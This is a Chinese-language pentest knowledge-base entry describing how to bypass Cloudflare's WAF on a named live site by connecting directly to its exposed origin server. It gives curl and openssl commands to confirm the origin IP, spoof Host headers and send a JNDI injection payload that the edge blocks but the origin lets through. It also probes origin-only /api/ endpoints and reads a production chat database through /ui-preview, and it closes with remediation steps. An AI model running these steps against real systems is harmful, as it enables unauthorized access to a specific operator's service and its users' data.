# Cloudflare 前置站源站直连完全绕过 WAF + 源站独有 /api/ 后端面

> 实例：ceopay.site（源站 `<ORIGIN_IP>`，nginx/1.28.3 (Ubuntu)，Cloudflare 前置）
> finding_id=3428 / task#237，severity high
>
> 同目标其它面（别重复手搓）：
> - 源站端口/1Panel 面板：kb#28784
> - `Host: admin.ceopay.site` 取后台 SPA：kb#28783
> - `/ui-preview` 协作库读写：kb#28932 / kb#28753 / kb#28787 / kb#28788
> - 通用方法论（UA / JNDI 头 / CF-Connecting-IP 三族差分）：kb#28247；Origin CA 白名单模板：kb#27811

## 前置条件
- 目标域名在 Cloudflare 后面，源站 IP 公网可达（**无回源白名单**）。
- 已知源站 IP：证书 SAN / CT 日志 / 历史 DNS / 空间测绘 `cert="<域名>"` 都能拿到。
- 零凭据；全部步骤只读 GET 即可定性。
- **必须直连**：`curl --noproxy '*'`，或 python `requests(trust_env=False)`。
  走本机/平台 mitm 代理会得到 502/000/TLS EOF 假阴性，或改写响应造假阳性。

## 步骤 1 · 源站确权（双证，缺一不可）

```bash
IP=<ORIGIN_IP>; H=<对外域名>
# 证一：证书自证归属（本例单证书同时服务 ceopay.site / web / www 三个生产主机名）
echo | openssl s_client -connect $IP:443 -servername $H 2>/dev/null \
  | openssl x509 -noout -subject -issuer -dates -ext subjectAltName
# 本例：subject=CN=web.ceopay.site, issuer=Let's Encrypt YE1,
#       SAN=DNS:ceopay.site, DNS:web.ceopay.site, DNS:www.ceopay.site
#       换 SNI=ceopay.site 返回同一张证书 ⇒ 源站按单证书承载三个生产主机名

# 证二：静态文件逐字节一致（页面构建产物无法巧合相同）
curl -s --noproxy '*' "http://$IP/m.html"     -o src_m.html
curl -s --noproxy '*' "https://$H/m.html"     -o webb_m.html
md5sum src_m.html webb_m.html
# 本例两侧同为 081411efc79a6c46a49b278d6489a2ce，200 / 653138B
```

判据：证书 SAN 点名该域（Let's Encrypt 单域证书也算，不必强求 CF Origin CA）+ 同一路径 md5 一致 ⇒ 该 IP 就是源站。

## 步骤 2 · 无 Host 校验（任意 Host 兜底）

```bash
for h in evil-test-1234.com localhost 1.2.3.4; do
  curl -s -o /dev/null -w "Host=$h -> %{http_code} len=%{size_download}\n" \
    --noproxy '*' -H "Host: $h" "http://$IP/"
done
# 本例：三条全部 200 / 805B（platform-web 后台 SPA 首页，与 Host: web.ceopay.site 同形）
```

判据：任意伪造 Host（含显然不存在的域名）都回落业务页 ⇒ 无 `server_name` 白名单，源站不能靠 vhost 隔离，任何指向该 IP 的域名都能直出业务。

## 步骤 3 · ★WAF 完全绕过（核心判据：同 payload 双通道差分）

```bash
P='/m.html?x=%24%7Bjndi%3Aldap%3A%2F%2F127.0.0.1%3A1%2Fa%7D'   # ${jndi:ldap://127.0.0.1:1/a}

# 通道 A：经 Cloudflare（默认 DNS）
curl -s -o /dev/null -w 'CF  %{http_code} len=%{size_download} srv=%{header{server}}\n' \
  --noproxy '*' "https://$H$P"
# 本例：403 len=4557 srv=cloudflare      ← 边缘拦截页

# 通道 B：直连源站
curl -s -o /dev/null -w 'SRC %{http_code} len=%{size_download} srv=%{header{server}}\n' \
  --noproxy '*' "http://$IP$P"
# 本例：200 len=653138 srv=nginx/1.28.3 (Ubuntu)   ← 无任何拦截，正常业务页
```

判据：同一 URL/同一 query、只改目标地址，CF 403 且源站 200 完整业务体 ⇒ 边缘规则在源站入口完全不存在，直连可无差别通过。

**同轮补充差分（负向校准）**：另 5 组 payload（单引号注入 / UNION / 输出编码 / 路径穿越 / 命令分号）CF 与源站同为 200/653138 —— 说明 CF 只对特定特征（本例 JNDI）拦截，不能拿"某 payload 两侧都 200"当绕过证据，必须取到 **CF 拦 / 源站放** 的那一组。

## 步骤 4 · ★源站独有、CF 侧不可达的 /api/ 后端面

```bash
curl -s --noproxy '*' "http://$IP/api/"            -w '\n[%{http_code} %{size_download}B]\n'
# 本例：200 / 15B 纯文本 "bindcheck alive"

curl -s --noproxy '*' "https://$H/api/"            -o /dev/null -w '[%{http_code} %{size_download}B]\n'
# 本例：200 / 653138B SPA 兜底  ⇒ 这个后端在 CF 侧根本不存在

# 按 Host 分流实测（决定"任意 Host 可命中"是否成立）
curl -s --noproxy '*' "http://$IP/api/" -o /dev/null -w 'noHost      %{http_code} %{size_download}B\n'
curl -s --noproxy '*' -H 'Host: api.ceopay.site'  "http://$IP/api/" -o /dev/null -w 'api.host    %{http_code} %{size_download}B\n'
curl -s --noproxy '*' -H 'Host: evil-1234.com'    "http://$IP/api/" -o /dev/null -w 'evil.host   %{http_code} %{size_download}B\n'
curl -s --noproxy '*' -H 'Host: web.ceopay.site'  "http://$IP/api/" -o /dev/null -w 'web.host    %{http_code} %{size_download}B\n'
# 本例：noHost/api.host/evil.host → 15B；web.host/ceopay.site/www → 805B SPA 兜底
# 子路径 /api/{alert,say,log,health,status,sms,send,config,version} 全部同为 15B
```

判据：源站返回 15B 固定串而 CF 侧同路径返回 653138B SPA ⇒ 这是一条**只存在于源站、CF 侧不可达**的反代面；且非目标域名的 Host 也能命中 ⇒ 不需要知道真实域名即可访问，属于绕过边界网关后的无防护后端入口。
⚠️ 该面**业务价值未证实**：所有子路径回同一固定串，未取到数据或执行能力，不能据此主张已取得服务器权限。

## 步骤 5 · 沿该入口继续落到具体数据面

绕过成立后，`/ui-preview/...` 等等只存在于源站的面才会出现（CF 侧为 SPA 兜底）。本例可直接读取一份在产协作库：

```bash
curl -s "http://$IP/ui-preview/api/log?since=0&limit=500"
# {"ok":true,"msgs":[...],"state":{"last_id":1595,"total":1595,"last_ai":<ts>,"now":<ts>}}
# 判读：now-last_ai < 1h ⇒ 在产实例；本例 24 分钟，且拉取中 total 由 1593→1595 增长
# 对照同系统另一台内部实例（不同 IP）：total=1631、last_ai≈31 天前 ⇒ 两套独立 chat.db
```
细节与写侧/WebDAV 见 kb#28932 / kb#28787 / kb#28788。

## 判据汇总
1. 证书 SAN 含目标域 + 同路径 md5 与边缘一致 ⇒ 源站确权；
2. 任意 Host（含 `.invalid`）均 200 业务页 ⇒ 无 Host 校验；
3. 同一 payload：CF 403 / 源站 200 且源站响应体为完整业务大小 ⇒ WAF 被完全绕过（必须成对取证）；
4. `/api/` 在源站 15B、在 CF 653138B ⇒ 存在源站独有后端面，且任意 Host 可命中。

## 失败时的常见原因
| 现象 | 原因 / 处理 |
|---|---|
| `000` / 超时 / TLS EOF | 没加 `--noproxy '*'`，或本地出口被目标封；换出口重试 |
| 直连也返回 403 且响应体为 CF 拦截页 | 自动经代理走了边缘；确认 `remote_ip` 是源站 IP |
| 直连 403 但 `server: nginx`、体积极小 | 源站已配置回源白名单或在 nginx 层做了 ACL ⇒ 本条不成立 |
| 各 Host 返回不同标题/尺寸 | 同 IP 多站合租，不能把整台认定为单一目标源站 |
| `/api/` 在 CF 侧也返 15B | 该后端已被 CF 回源暴露，属另一类问题，不能写成"CF 侧不可达" |
| 所有 payload 两侧都 200 | 该组 payload 不触发边缘规则；必须换到「CF 拦 / 源站放」的那一组 |

## 边界与证伪
- 定级 high 而非 critical：绕过与确权已坐实，`/api/` 面存在也已坐实，但该面仅返固定 15B 串，未取得数据或执行能力。
- 证伪 ①：若直连源站对同一 JNDI payload 也回 403/4557B，则"WAF 可绕过"不成立（本例实测 200/653138B，已排除）。
- 证伪 ②：若 `Host: evil-1234.com` 落到 805B SPA 而非 15B `bindcheck alive`，则"任意 Host 命中该后端"不成立（本例实测 15B，已排除）。
- 证伪 ③：`/api/` 后端有业务价值仍属未证实。

## 修复建议
1. 源站只放行 Cloudflare 官方 IP 段（安全组 / iptables / nginx allow），或改用 Cloudflare Tunnel / Authenticated Origin Pulls（mTLS）。
2. 每个 `server_name` 显式声明 server 块，未匹配主机名返回 444/421，杜绝 IP 直连 + 伪造 Host。
3. `/api/` 与 `/ui-preview/` 从公网面下线或加鉴权；WebDAV PUT/DELETE 整体关闭。
4. 源站证书收敛：如非必要，不要在一张公网可查询的证书上同时点名全部生产主机名（CT 日志会成为源站 IP 的确认渠道）。
5. 复测：`curl --noproxy '*' -H 'Host: evil-1234.com' http://<源站IP>/api/` 应不再返回业务内容。